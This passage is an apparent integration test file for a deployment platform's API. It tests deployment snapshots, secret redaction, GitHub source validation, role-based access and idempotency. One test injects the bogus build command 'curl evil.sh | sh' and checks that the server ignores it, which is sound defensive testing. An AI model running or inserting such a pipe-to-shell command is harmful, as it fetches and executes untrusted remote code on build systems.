import crypto from 'node:crypto';
import {
  type ApiErrorResponse,
  type ApiSuccessResponse,
  type AuthResponse,
  type DeploymentDTO,
  deploymentDtoSchema,
  type PaginatedDeploymentsResponse,
  type ProjectDetailDTO,
  type ProjectEnvironmentDTO,
  type ProjectRole,
} from '@shipit/shared';
import request from 'supertest';
import { afterAll, describe, expect, it, vi } from 'vitest';
import { createApp } from '../src/app.js';
import { parseSecretEncryptionEnv } from '../src/config/env.js';
import { logger } from '../src/config/logger.js';
import {
  createGitHubIntegration,
  FetchGitHubApiClient,
  InMemoryOAuthStateStore,
  parseGitHubEnv,
} from '../src/integrations/github/index.js';
import { gitHubInstallationRepository } from '../src/repositories/githubInstallation.repository.js';
import { prisma } from '../src/repositories/prisma.js';
import {
  assertDeploymentTransition,
  canTransitionDeploymentStatus,
  createDeploymentService,
} from '../src/services/deployment.service.js';
import { createProjectDeploymentService } from '../src/services/projectDeployment.service.js';
import {
  createSecretEncryptionService,
  SecretDecryptionFailedError,
  SecretEncryptionKeyUnavailableError,
  type SecretEncryptionProvider,
} from '../src/utils/secretEncryption.js';

const TEST_APP_ID = '663322';
const TEST_WEBHOOK_SECRET = 'deploy-lifecycle-webhook-secret-12345';
const TEST_ENCRYPTION_KEY = crypto.randomBytes(32).toString('base64');
const TEST_ENCRYPTION_KEY_V2 = crypto.randomBytes(32).toString('base64');

function generateTestKeyPair() {
  return crypto.generateKeyPairSync('rsa', {
    modulusLength: 2048,
    publicKeyEncoding: { type: 'spki', format: 'pem' },
    privateKeyEncoding: { type: 'pkcs1', format: 'pem' },
  });
}

function createUniqueBigIntId(): bigint {
  const base = 9007199254740993n;
  const offset = BigInt(crypto.randomInt(10, 1_000_000_000));
  return base + offset;
}

describe('Phase 2.3.2 — Deployment Lifecycle & API', () => {
  const keyPair = generateTestKeyPair();
  const githubEnv = parseGitHubEnv({
    GITHUB_APP_ID: TEST_APP_ID,
    GITHUB_APP_CLIENT_ID: 'Iv1.deploylife663322',
    GITHUB_APP_CLIENT_SECRET: 'deploy-lifecycle-client-secret-do-not-leak',
    GITHUB_APP_PRIVATE_KEY: keyPair.privateKey,
    GITHUB_APP_NAME: 'shipit-deploy-lifecycle-test-app',
    GITHUB_APP_WEBHOOK_SECRET: TEST_WEBHOOK_SECRET,
    GITHUB_APP_CALLBACK_URL: 'http://localhost:4000/api/v1/github/callback',
  });

  const encryptionService = createSecretEncryptionService(
    parseSecretEncryptionEnv({
      ENV_VAR_ENCRYPTION_KEY: TEST_ENCRYPTION_KEY,
      ENV_VAR_ENCRYPTION_KEY_ID: 'k1',
    }),
  );
  const projectConfigService = createProjectDeploymentService({
    encryptionProvider: encryptionService,
  });

  const createdUserIds: string[] = [];
  const createdProjectIds: string[] = [];
  const createdInstallationIds: bigint[] = [];

  const baseApp = createApp({
    projectDeploymentService: projectConfigService,
  });

  function buildAppWithGitHubFetch(
    fetchFn: typeof fetch,
    customEncryption: SecretEncryptionProvider = encryptionService,
  ) {
    const integration = createGitHubIntegration(githubEnv, {
      stateStore: new InMemoryOAuthStateStore(false),
      apiClient: new FetchGitHubApiClient({ fetchFn }),
    });
    const deploymentSvc = createDeploymentService({
      sourceResolver: integration.sourceResolutionService,
      encryptionProvider: customEncryption,
    });
    const cfgSvc =
      customEncryption === encryptionService
        ? projectConfigService
        : createProjectDeploymentService({ encryptionProvider: customEncryption });
    return {
      app: createApp({
        gitHubInstallationService: integration.installationService,
        gitHubWebhookService: integration.webhookService,
        gitHubRepositoryDiscoveryService: integration.repositoryDiscoveryService,
        gitHubSourceResolutionService: integration.sourceResolutionService,
        projectDeploymentService: cfgSvc,
        deploymentService: deploymentSvc,
      }),
      integration,
      deploymentService: deploymentSvc,
    };
  }

  function createGitHubFetchMock(options: {
    repos: Array<{
      id: string;
      name: string;
      ownerLogin?: string;
      defaultBranch?: string;
      archived?: boolean;
      disabled?: boolean;
    }>;
    commits?: Record<
      string,
      { sha: string; message?: string } | { status: number; message?: string }
    >;
    tokenSecret?: string;
    onRepoListCall?: () => Promise<void> | void;
    onCommitResolveCall?: (ref: string) => Promise<void> | void;
  }) {
    const tokenSecret = options.tokenSecret ?? 'ghs_deploymentLifecycleSecretToken77';
    const requestedPaths: string[] = [];

    const fetchFn = vi.fn<typeof fetch>(async (input) => {
      const rawUrl = typeof input === 'string' ? input : input instanceof URL ? input.href : input.url;
      const parsedUrl = new URL(rawUrl);
      requestedPaths.push(parsedUrl.pathname);

      if (parsedUrl.pathname.endsWith('/access_tokens')) {
        return new Response(
          JSON.stringify({
            token: tokenSecret,
            expires_at: '2026-12-18T12:00:00Z',
            permissions: { contents: 'read', metadata: 'read' },
          }),
          { status: 201, headers: { 'content-type': 'application/json' } },
        );
      }

      if (parsedUrl.pathname.endsWith('/installation/repositories')) {
        if (options.onRepoListCall) {
          await options.onRepoListCall();
        }
        const rawItems = options.repos.map((r) => {
          const owner = r.ownerLogin ?? 'shipit-org';
          const fullName = `${owner}/${r.name}`;
          return `{"id":${r.id},"node_id":${JSON.stringify(`R_${r.name}`)},"name":${JSON.stringify(r.name)},"full_name":${JSON.stringify(fullName)},"owner":{"id":9007199254740998,"login":${JSON.stringify(owner)},"type":"Organization"},"description":"Deployment lifecycle test repo","private":true,"default_branch":${JSON.stringify(r.defaultBranch ?? 'main')},"html_url":${JSON.stringify(`https://github.com/${fullName}`)},"archived":${JSON.stringify(r.archived ?? false)},"disabled":${JSON.stringify(r.disabled ?? false)}}`;
        });
        return new Response(
          `{"total_count":${options.repos.length},"repositories":[${rawItems.join(',')}]}`,
          { status: 200, headers: { 'content-type': 'application/json' } },
        );
      }

      if (parsedUrl.pathname.includes('/commits/')) {
        const refSegment = decodeURIComponent(parsedUrl.pathname.split('/commits/')[1] ?? '');
        if (options.onCommitResolveCall) {
          await options.onCommitResolveCall(refSegment);
        }
        const spec = options.commits?.[refSegment];
        if (!spec) {
          return new Response(JSON.stringify({ message: 'No commit found for SHA' }), {
            status: 422,
            headers: { 'content-type': 'application/json' },
          });
        }
        if ('status' in spec) {
          const headers: Record<string, string> = { 'content-type': 'application/json' };
          if (spec.status === 429) {
            headers['retry-after'] = '30';
          }
          return new Response(JSON.stringify({ message: spec.message ?? 'Upstream error' }), {
            status: spec.status,
            headers,
          });
        }
        return new Response(
          JSON.stringify({
            sha: spec.sha,
            commit: { message: spec.message ?? `Commit for ${refSegment}` },
          }),
          { status: 200, headers: { 'content-type': 'application/json' } },
        );
      }

      return new Response(JSON.stringify({ message: 'Unexpected path' }), { status: 404 });
    });

    return { fetchFn, requestedPaths, tokenSecret };
  }

  async function registerUser(prefix: string) {
    const email = `${prefix}-${crypto.randomUUID()}@deploylife.shipit.local`;
    const res = await request(baseApp).post('/api/v1/auth/register').send({
      name: `DeployLife ${prefix}`,
      email,
      password: 'LifecyclePassword123',
    });
    expect(res.status).toBe(201);
    const body = res.body as ApiSuccessResponse<AuthResponse>;
    createdUserIds.push(body.data.user.id);
    return {
      id: body.data.user.id,
      email: body.data.user.email,
      accessToken: body.data.accessToken,
    };
  }

  async function createProject(ownerToken: string, name: string) {
    const res = await request(baseApp)
      .post('/api/v1/projects')
      .set('Authorization', `Bearer ${ownerToken}`)
      .send({ name });
    expect(res.status).toBe(201);
    const project = (res.body as ApiSuccessResponse<ProjectDetailDTO>).data;
    createdProjectIds.push(project.id);
    return project;
  }

  async function addProjectMember(
    ownerToken: string,
    projectId: string,
    email: string,
    role: Exclude<ProjectRole, 'OWNER'>,
  ) {
    const res = await request(baseApp)
      .post(`/api/v1/projects/${projectId}/members`)
      .set('Authorization', `Bearer ${ownerToken}`)
      .send({ email, role });
    expect(res.status).toBe(201);
  }

  async function seedActiveInstallationAndSelectRepo(params: {
    appInstance: ReturnType<typeof createApp>;
    ownerId: string;
    ownerToken: string;
    projectId: string;
    repoId: bigint;
    installationStatus?: 'ACTIVE' | 'SUSPENDED' | 'DISCONNECTED';
  }) {
    const githubInstallationId = createUniqueBigIntId();
    createdInstallationIds.push(githubInstallationId);

    const installation = await gitHubInstallationRepository.upsertVerifiedInstallation({
      githubInstallationId,
      appId: BigInt(TEST_APP_ID),
      accountId: createUniqueBigIntId(),
      accountLogin: `deploy-life-org-${githubInstallationId.toString()}`,
      accountType: 'ORGANIZATION',
      targetType: 'Organization',
      repositorySelection: 'selected',
      permissions: { contents: 'read', metadata: 'read' },
      connectedByUserId: params.ownerId,
      connectedGithubUserId: createUniqueBigIntId(),
      connectedGithubLogin: 'deploy-life-gh-owner',
      suspendedAt: null,
    });

    const linkRes = await request(params.appInstance)
      .put(`/api/v1/projects/${params.projectId}/github/installation`)
      .set('Authorization', `Bearer ${params.ownerToken}`)
      .send({ installationId: githubInstallationId.toString() });
    expect(linkRes.status).toBe(200);

    const selectRes = await request(params.appInstance)
      .put(`/api/v1/projects/${params.projectId}/github/repository`)
      .set('Authorization', `Bearer ${params.ownerToken}`)
      .send({ repositoryId: params.repoId.toString() });
    expect(selectRes.status).toBe(200);

    if (params.installationStatus && params.installationStatus !== 'ACTIVE') {
      await gitHubInstallationRepository.updateLifecycle(installation.id, {
        status: params.installationStatus,
        suspendedAt: params.installationStatus === 'SUSPENDED' ? new Date() : null,
        disconnectedAt: params.installationStatus === 'DISCONNECTED' ? new Date() : null,
      });
    }

    return { installation, githubInstallationId };
  }

  afterAll(async () => {
    if (createdProjectIds.length > 0) {
      await prisma.project.deleteMany({ where: { id: { in: createdProjectIds } } });
    }
    if (createdInstallationIds.length > 0) {
      await prisma.gitHubInstallation.deleteMany({
        where: { githubInstallationId: { in: createdInstallationIds } },
      });
    }
    if (createdUserIds.length > 0) {
      await prisma.user.deleteMany({ where: { id: { in: createdUserIds } } });
    }
  });

  describe('State Machine & Domain Invariants', () => {
    it('enforces valid QUEUED -> CANCELLED transitions and rejects invalid transitions', () => {
      expect(canTransitionDeploymentStatus('QUEUED', 'CANCELLED')).toBe(true);
      expect(canTransitionDeploymentStatus('QUEUED', 'QUEUED')).toBe(false);
      expect(canTransitionDeploymentStatus('CANCELLED', 'QUEUED')).toBe(false);
      expect(canTransitionDeploymentStatus('CANCELLED', 'CANCELLED')).toBe(false);

      expect(() => assertDeploymentTransition('QUEUED', 'CANCELLED')).not.toThrow();
      expect(() => assertDeploymentTransition('CANCELLED', 'QUEUED')).toThrowError(
        /cannot transition/i,
      );
      expect(() => assertDeploymentTransition('CANCELLED', 'CANCELLED')).toThrowError(
        /cannot transition/i,
      );
    });
  });

  describe('Snapshot Immutability, BigInt Precision & Secret Isolation', () => {
    it('persists immutable source/config/environment snapshots, preserves BigInt IDs, and excludes secrets', async () => {
      const owner = await registerUser('snap-owner');
      const project = await createProject(owner.accessToken, 'Snapshot Immutability Project');
      const repoId = createUniqueBigIntId();
      const mainSha = 'a1b2c3d4e5f60718293a4b5c6d7e8f9012345678';
      const featureSha = 'ffffffffeeeeeeee111111112222222233333333';

      const mock = createGitHubFetchMock({
        repos: [{ id: repoId.toString(), name: 'immutable-app', defaultBranch: 'main' }],
        commits: {
          main: { sha: mainSha, message: 'feat: initial production snapshot' },
          'feature/v2': { sha: featureSha, message: 'feat: explicit ref override' },
        },
      });
      const { app } = buildAppWithGitHubFetch(mock.fetchFn);

      const { githubInstallationId } = await seedActiveInstallationAndSelectRepo({
        appInstance: app,
        ownerId: owner.id,
        ownerToken: owner.accessToken,
        projectId: project.id,
        repoId,
      });

      // Configure non-Node build config + environment + secret variable
      const cfgRes = await request(app)
        .put(`/api/v1/projects/${project.id}/deployment-config`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({
          framework: 'NEXTJS',
          runtime: 'NODEJS',
          runtimeVersion: '20.11',
          packageManager: 'PNPM',
          installCommand: 'pnpm install --frozen-lockfile',
          buildCommand: 'pnpm build',
          startCommand: 'pnpm start',
          rootDirectory: 'apps/web',
          outputDirectory: '.next',
          buildMetadata: { edge: true },
        });
      expect(cfgRes.status).toBe(200);

      const envRes = await request(app)
        .post(`/api/v1/projects/${project.id}/environments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({
          type: 'PRODUCTION',
          name: 'Production',
          slug: 'production',
          branch: 'main',
          deploymentConfigOverrides: { buildCommand: 'pnpm build:prod' },
        });
      expect(envRes.status).toBe(201);
      const env = (envRes.body as ApiSuccessResponse<ProjectEnvironmentDTO>).data;

      const secretVal = 'TOP_SECRET_STRIPE_KEY_MUST_NOT_COPY_TO_DEPLOYMENT';
      const varRes = await request(app)
        .post(`/api/v1/projects/${project.id}/environments/${env.id}/variables`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ key: 'STRIPE_SECRET', value: secretVal, isSecret: true });
      expect(varRes.status).toBe(201);

      // Client tries injecting bogus snapshot metadata & status (must be stripped/ignored!)
      const createRes = await request(app)
        .post(`/api/v1/projects/${project.id}/deployments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({
          environmentId: env.id,
          status: 'CANCELLED',
          commitSha: '0000000000000000000000000000000000000000',
          repositoryFullName: 'attacker/hijacked-repo',
          buildCommand: 'curl evil.sh | sh',
        });
      expect(createRes.status).toBe(201);
      const deployment = (createRes.body as ApiSuccessResponse<DeploymentDTO>).data;
      expect(deploymentDtoSchema.safeParse(deployment).success).toBe(true);

      // Verify exact server-resolved snapshot + BigInt decimal string precision
      expect(deployment.status).toBe('QUEUED');
      expect(deployment.githubInstallationId).toBe(githubInstallationId.toString());
      expect(deployment.githubRepositoryId).toBe(repoId.toString());
      expect(deployment.repositoryFullName).toBe('shipit-org/immutable-app');
      expect(deployment.gitRef).toBe('main');
      expect(deployment.commitSha).toBe(mainSha);
      expect(deployment.commitMessage).toBe('feat: initial production snapshot');
      expect(deployment.framework).toBe('NEXTJS');
      expect(deployment.buildCommand).toBe('pnpm build');
      expect(deployment.environmentConfigOverrides).toEqual({ buildCommand: 'pnpm build:prod' });

      // Ensure /repositories/{id} was NEVER called directly for access proof
      expect(mock.requestedPaths.some((p) => p.includes('/installation/repositories'))).toBe(true);
      expect(mock.requestedPaths.some((p) => /^\/repositories\/\d+/.test(p))).toBe(false);

      // Ensure secrets never appear in deployment row or response
      const dbDeployment = await prisma.deployment.findUnique({ where: { id: deployment.id } });
      expect(
        JSON.stringify(dbDeployment, (_k: string, v: unknown) =>
          typeof v === 'bigint' ? v.toString() : v,
        ),
      ).not.toContain(secretVal);
      expect(JSON.stringify(createRes.body)).not.toContain(secretVal);
      expect(JSON.stringify(createRes.body)).not.toContain(mock.tokenSecret);

      // Mutate project deployment config, mutate & delete environment, and unlink repo
      await request(app)
        .put(`/api/v1/projects/${project.id}/deployment-config`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({
          framework: 'FASTAPI',
          runtime: 'PYTHON',
          buildCommand: 'pip install .',
          rootDirectory: 'backend',
        });

      await request(app)
        .patch(`/api/v1/projects/${project.id}/environments/${env.id}`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ name: 'Renamed Prod', deploymentConfigOverrides: { rootDirectory: 'other' } });

      await request(app)
        .delete(`/api/v1/projects/${project.id}/environments/${env.id}`)
        .set('Authorization', `Bearer ${owner.accessToken}`);

      await request(app)
        .delete(`/api/v1/projects/${project.id}/github/repository`)
        .set('Authorization', `Bearer ${owner.accessToken}`);

      // Deployment snapshot must survive unchanged
      const afterDetail = await request(app)
        .get(`/api/v1/projects/${project.id}/deployments/${deployment.id}`)
        .set('Authorization', `Bearer ${owner.accessToken}`);
      expect(afterDetail.status).toBe(200);
      const retained = (afterDetail.body as ApiSuccessResponse<DeploymentDTO>).data;
      expect(retained.environmentId).toBeNull();
      expect(retained.projectGitHubRepositoryId).toBeNull();
      expect(retained.environmentName).toBe('Production');
      expect(retained.framework).toBe('NEXTJS');
      expect(retained.buildCommand).toBe('pnpm build');
      expect(retained.rootDirectory).toBe('apps/web');
      expect(retained.environmentConfigOverrides).toEqual({ buildCommand: 'pnpm build:prod' });
      expect(retained.repositoryFullName).toBe('shipit-org/immutable-app');
      expect(retained.githubRepositoryId).toBe(repoId.toString());
    });
  });

  describe('Source Validation & Error Handling', () => {
    it('rejects missing selection, inactive installation, inaccessible/archived/disabled repo, invalid ref, and GitHub failures without creating rows', async () => {
      const owner = await registerUser('src-owner');
      const project = await createProject(owner.accessToken, 'Source Validation Project');
      const repoId = createUniqueBigIntId();

      const envRes = await request(baseApp)
        .post(`/api/v1/projects/${project.id}/environments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ type: 'DEVELOPMENT', name: 'Development', slug: 'development', branch: 'develop' });
      const envId = (envRes.body as ApiSuccessResponse<ProjectEnvironmentDTO>).data.id;

      // 1. No linked GitHub installation
      const noInstall = await request(baseApp)
        .post(`/api/v1/projects/${project.id}/deployments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ environmentId: envId });
      expect(noInstall.status).toBe(409);
      expect((noInstall.body as ApiErrorResponse).error.code).toBe(
        'PROJECT_GITHUB_INSTALLATION_NOT_LINKED',
      );

      // Seed installation + repo for failure checks
      const tokenSecret = 'ghs_srcValidationMustNeverLeak999';
      let currentMock = createGitHubFetchMock({
        repos: [{ id: repoId.toString(), name: 'src-repo' }],
        commits: {
          develop: { sha: '1111222233334444555566667777888899990000' },
          rate_limited_ref: { status: 429, message: 'Rate limit raw github msg' },
          upstream_500_ref: { status: 500, message: `Upstream error with ${tokenSecret}` },
        },
        tokenSecret,
      });
      const built = buildAppWithGitHubFetch((...args: Parameters<typeof fetch>) =>
        currentMock.fetchFn(...args),
      );

      const { installation } = await seedActiveInstallationAndSelectRepo({
        appInstance: built.app,
        ownerId: owner.id,
        ownerToken: owner.accessToken,
        projectId: project.id,
        repoId,
      });

      // 2. Invalid git reference -> 422
      const badRef = await request(built.app)
        .post(`/api/v1/projects/${project.id}/deployments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ environmentId: envId, ref: 'nonexistent/branch' });
      expect(badRef.status).toBe(422);
      expect((badRef.body as ApiErrorResponse).error.code).toBe('INVALID_DEPLOYMENT_GIT_REF');

      // 3. GitHub rate limit -> 429
      const rateLimited = await request(built.app)
        .post(`/api/v1/projects/${project.id}/deployments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ environmentId: envId, ref: 'rate_limited_ref' });
      expect(rateLimited.status).toBe(429);
      expect((rateLimited.body as ApiErrorResponse).error.code).toBe('GITHUB_RATE_LIMITED');

      // 4. GitHub upstream 500 -> 502 with secret redaction
      const upstream500 = await request(built.app)
        .post(`/api/v1/projects/${project.id}/deployments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ environmentId: envId, ref: 'upstream_500_ref' });
      expect(upstream500.status).toBe(502);
      expect(JSON.stringify(upstream500.body)).not.toContain(tokenSecret);

      // 5. Repository no longer returned by /installation/repositories -> 404
      currentMock = createGitHubFetchMock({ repos: [], tokenSecret });
      const missingInDiscovery = await request(built.app)
        .post(`/api/v1/projects/${project.id}/deployments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ environmentId: envId });
      expect(missingInDiscovery.status).toBe(404);
      expect((missingInDiscovery.body as ApiErrorResponse).error.code).toBe(
        'GITHUB_REPOSITORY_NOT_ACCESSIBLE',
      );

      // 6. Archived repository on GitHub -> 409
      currentMock = createGitHubFetchMock({
        repos: [{ id: repoId.toString(), name: 'src-repo', archived: true }],
        tokenSecret,
      });
      const archivedRepo = await request(built.app)
        .post(`/api/v1/projects/${project.id}/deployments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ environmentId: envId });
      expect(archivedRepo.status).toBe(409);
      expect((archivedRepo.body as ApiErrorResponse).error.code).toBe('GITHUB_REPOSITORY_ARCHIVED');

      // 7. Inactive / suspended installation -> 409
      await gitHubInstallationRepository.updateLifecycle(installation.id, {
        status: 'SUSPENDED',
        suspendedAt: new Date(),
      });
      const suspended = await request(built.app)
        .post(`/api/v1/projects/${project.id}/deployments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ environmentId: envId });
      expect(suspended.status).toBe(409);
      expect((suspended.body as ApiErrorResponse).error.code).toBe('GITHUB_INSTALLATION_NOT_ACTIVE');

      // Confirm zero deployment records persisted after all rejected attempts
      const count = await prisma.deployment.count({ where: { projectId: project.id } });
      expect(count).toBe(0);
    });
  });

  describe('RBAC, Cross-Project Isolation, Pagination & Route Parity', () => {
    it('allows OWNER/ADMIN create/cancel, restricts DEVELOPER/VIEWER to reads, hides non-member projects, and paginates deterministically', async () => {
      const owner = await registerUser('rbac-owner');
      const admin = await registerUser('rbac-admin');
      const developer = await registerUser('rbac-dev');
      const viewer = await registerUser('rbac-viewer');
      const outsider = await registerUser('rbac-outsider');

      const project = await createProject(owner.accessToken, 'RBAC Deployment Lifecycle Project');
      const otherProject = await createProject(outsider.accessToken, 'Outsider Isolation Project');

      await addProjectMember(owner.accessToken, project.id, admin.email, 'ADMIN');
      await addProjectMember(owner.accessToken, project.id, developer.email, 'DEVELOPER');
      await addProjectMember(owner.accessToken, project.id, viewer.email, 'VIEWER');

      const repoId = createUniqueBigIntId();
      const sha1 = 'aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa';
      const sha2 = 'bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb';
      const mock = createGitHubFetchMock({
        repos: [{ id: repoId.toString(), name: 'rbac-repo', defaultBranch: 'main' }],
        commits: {
          main: { sha: sha1, message: 'main commit' },
          staging: { sha: sha2, message: 'staging commit' },
        },
      });
      const { app } = buildAppWithGitHubFetch(mock.fetchFn);

      await seedActiveInstallationAndSelectRepo({
        appInstance: app,
        ownerId: owner.id,
        ownerToken: owner.accessToken,
        projectId: project.id,
        repoId,
      });

      const prodEnv = (
        (
          await request(app)
            .post(`/api/v1/projects/${project.id}/environments`)
            .set('Authorization', `Bearer ${owner.accessToken}`)
            .send({ type: 'PRODUCTION', name: 'Production', slug: 'production', branch: 'main' })
        ).body as ApiSuccessResponse<ProjectEnvironmentDTO>
      ).data;

      const previewEnv = (
        (
          await request(app)
            .post(`/api/v1/projects/${project.id}/environments`)
            .set('Authorization', `Bearer ${owner.accessToken}`)
            .send({ type: 'PREVIEW', name: 'Preview', slug: 'preview', branch: 'staging' })
        ).body as ApiSuccessResponse<ProjectEnvironmentDTO>
      ).data;

      // ADMIN creates deployment even though OWNER connected the GitHub installation (via /api/projects mount)
      const adminCreate = await request(app)
        .post(`/api/projects/${project.id}/deployments`)
        .set('Authorization', `Bearer ${admin.accessToken}`)
        .send({ environmentId: prodEnv.id });
      expect(adminCreate.status).toBe(201);
      const dep1 = (adminCreate.body as ApiSuccessResponse<DeploymentDTO>).data;
      expect(dep1.createdByUser.id).toBe(admin.id);

      // OWNER creates second deployment in previewEnv (uses environment branch 'staging')
      const ownerCreate = await request(app)
        .post(`/api/v1/projects/${project.id}/deployments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ environmentId: previewEnv.id });
      expect(ownerCreate.status).toBe(201);
      const dep2 = (ownerCreate.body as ApiSuccessResponse<DeploymentDTO>).data;
      expect(dep2.gitRef).toBe('staging');
      expect(dep2.commitSha).toBe(sha2);

      // DEVELOPER & VIEWER can list and read detail, but receive 403 on create & cancel
      for (const reader of [developer, viewer]) {
        const listRes = await request(app)
          .get(`/api/projects/${project.id}/deployments`)
          .set('Authorization', `Bearer ${reader.accessToken}`);
        expect(listRes.status).toBe(200);
        expect(
          (listRes.body as ApiSuccessResponse<PaginatedDeploymentsResponse>).data.items,
        ).toHaveLength(2);

        const detailRes = await request(app)
          .get(`/api/v1/projects/${project.id}/deployments/${dep1.id}`)
          .set('Authorization', `Bearer ${reader.accessToken}`);
        expect(detailRes.status).toBe(200);

        const createDenied = await request(app)
          .post(`/api/v1/projects/${project.id}/deployments`)
          .set('Authorization', `Bearer ${reader.accessToken}`)
          .send({ environmentId: prodEnv.id });
        expect(createDenied.status).toBe(403);

        const cancelDenied = await request(app)
          .post(`/api/v1/projects/${project.id}/deployments/${dep1.id}/cancel`)
          .set('Authorization', `Bearer ${reader.accessToken}`)
          .send({});
        expect(cancelDenied.status).toBe(403);
      }

      // Outsider receives hidden 404 on both mounts + cross-project access fails
      for (const prefix of ['/api/v1/projects', '/api/projects']) {
        const hiddenList = await request(app)
          .get(`${prefix}/${project.id}/deployments`)
          .set('Authorization', `Bearer ${outsider.accessToken}`);
        expect(hiddenList.status).toBe(404);
        expect((hiddenList.body as ApiErrorResponse).error.code).toBe('PROJECT_NOT_FOUND');
      }

      const crossDetail = await request(app)
        .get(`/api/v1/projects/${otherProject.id}/deployments/${dep1.id}`)
        .set('Authorization', `Bearer ${outsider.accessToken}`);
      expect(crossDetail.status).toBe(404);
      expect((crossDetail.body as ApiErrorResponse).error.code).toBe('DEPLOYMENT_NOT_FOUND');

      const crossEnvList = await request(app)
        .get(`/api/v1/projects/${otherProject.id}/environments/${prodEnv.id}/deployments`)
        .set('Authorization', `Bearer ${outsider.accessToken}`);
      expect(crossEnvList.status).toBe(404);

      // OWNER cancels dep1 idempotently twice -> original cancelledAt/cancelledByUser preserved
      const cancel1 = await request(app)
        .post(`/api/v1/projects/${project.id}/deployments/${dep1.id}/cancel`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .send({ reason: 'Wrong branch deployed' });
      expect(cancel1.status).toBe(200);
      const cancelled1 = (cancel1.body as ApiSuccessResponse<DeploymentDTO>).data;
      expect(cancelled1.status).toBe('CANCELLED');
      expect(cancelled1.statusReason).toBe('Wrong branch deployed');
      expect(cancelled1.cancelledByUser?.id).toBe(owner.id);

      const cancel2 = await request(app)
        .post(`/api/v1/projects/${project.id}/deployments/${dep1.id}/cancel`)
        .set('Authorization', `Bearer ${admin.accessToken}`)
        .send({ reason: 'Second cancel should be idempotent no-op' });
      expect(cancel2.status).toBe(200);
      const cancelled2 = (cancel2.body as ApiSuccessResponse<DeploymentDTO>).data;
      expect(cancelled2.cancelledAt).toBe(cancelled1.cancelledAt);
      expect(cancelled2.cancelledByUser?.id).toBe(owner.id);
      expect(cancelled2.statusReason).toBe('Wrong branch deployed');

      // Filter by status, environment, and paginate limit=1
      const envFiltered = await request(app)
        .get(`/api/v1/projects/${project.id}/environments/${previewEnv.id}/deployments`)
        .set('Authorization', `Bearer ${owner.accessToken}`);
      expect(envFiltered.status).toBe(200);
      expect(
        (envFiltered.body as ApiSuccessResponse<PaginatedDeploymentsResponse>).data.items.map(
          (d) => d.id,
        ),
      ).toEqual([dep2.id]);

      const page1 = await request(app)
        .get(`/api/v1/projects/${project.id}/deployments?page=1&limit=1`)
        .set('Authorization', `Bearer ${owner.accessToken}`);
      const page1Body = (page1.body as ApiSuccessResponse<PaginatedDeploymentsResponse>).data;
      expect(page1Body.items.map((d) => d.id)).toEqual([dep2.id]);
      expect(page1Body.pagination.hasNextPage).toBe(true);

      const page2 = await request(app)
        .get(`/api/v1/projects/${project.id}/deployments?page=2&limit=1&status=CANCELLED`)
        .set('Authorization', `Bearer ${owner.accessToken}`);
      expect(page2.status).toBe(200);
      expect(
        (page2.body as ApiSuccessResponse<PaginatedDeploymentsResponse>).data.items,
      ).toHaveLength(0);
    });
  });

  describe('Concurrency, Idempotency & Log Safety', () => {
    it('deduplicates concurrent and replayed idempotent creations cleanly and serializes concurrent cancellations', async () => {
      const owner = await registerUser('conc-owner');
      const project = await createProject(owner.accessToken, 'Idempotency & Concurrency Project');
      const repoId = createUniqueBigIntId();
      const sha = 'cccccccccccccccccccccccccccccccccccccccc';

      const mock = createGitHubFetchMock({
        repos: [{ id: repoId.toString(), name: 'conc-repo' }],
        commits: { main: { sha, message: 'concurrent commit' } },
      });
      const { app } = buildAppWithGitHubFetch(mock.fetchFn);

      await seedActiveInstallationAndSelectRepo({
        appInstance: app,
        ownerId: owner.id,
        ownerToken: owner.accessToken,
        projectId: project.id,
        repoId,
      });

      const env = (
        (
          await request(app)
            .post(`/api/v1/projects/${project.id}/environments`)
            .set('Authorization', `Bearer ${owner.accessToken}`)
            .send({ type: 'PRODUCTION', name: 'Production', slug: 'production', branch: 'main' })
        ).body as ApiSuccessResponse<ProjectEnvironmentDTO>
      ).data;

      const idemKey = `deploy-req-${crypto.randomUUID()}`;

      // Concurrent submissions sharing Idempotency-Key header
      const [r1, r2] = await Promise.all([
        request(app)
          .post(`/api/v1/projects/${project.id}/deployments`)
          .set('Authorization', `Bearer ${owner.accessToken}`)
          .set('Idempotency-Key', idemKey)
          .send({ environmentId: env.id }),
        request(app)
          .post(`/api/v1/projects/${project.id}/deployments`)
          .set('Authorization', `Bearer ${owner.accessToken}`)
          .set('Idempotency-Key', idemKey)
          .send({ environmentId: env.id }),
      ]);
      expect([200, 201]).toContain(r1.status);
      expect([200, 201]).toContain(r2.status);
      const id1 = (r1.body as ApiSuccessResponse<DeploymentDTO>).data.id;
      const id2 = (r2.body as ApiSuccessResponse<DeploymentDTO>).data.id;
      expect(id1).toBe(id2);

      // Subsequent replay returns 200 without hitting GitHub again
      const callsBeforeReplay = mock.fetchFn.mock.calls.length;
      const replay = await request(app)
        .post(`/api/v1/projects/${project.id}/deployments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .set('Idempotency-Key', idemKey)
        .send({ environmentId: env.id });
      expect(replay.status).toBe(200);
      expect((replay.body as ApiSuccessResponse<DeploymentDTO>).data.id).toBe(id1);
      expect(mock.fetchFn.mock.calls.length).toBe(callsBeforeReplay);

      // Different payload reusing same key -> 409 conflict
      const conflictKey = await request(app)
        .post(`/api/v1/projects/${project.id}/deployments`)
        .set('Authorization', `Bearer ${owner.accessToken}`)
        .set('Idempotency-Key', idemKey)
        .send({ environmentId: env.id, ref: 'other-ref' });
      expect(conflictKey.status).toBe(409);
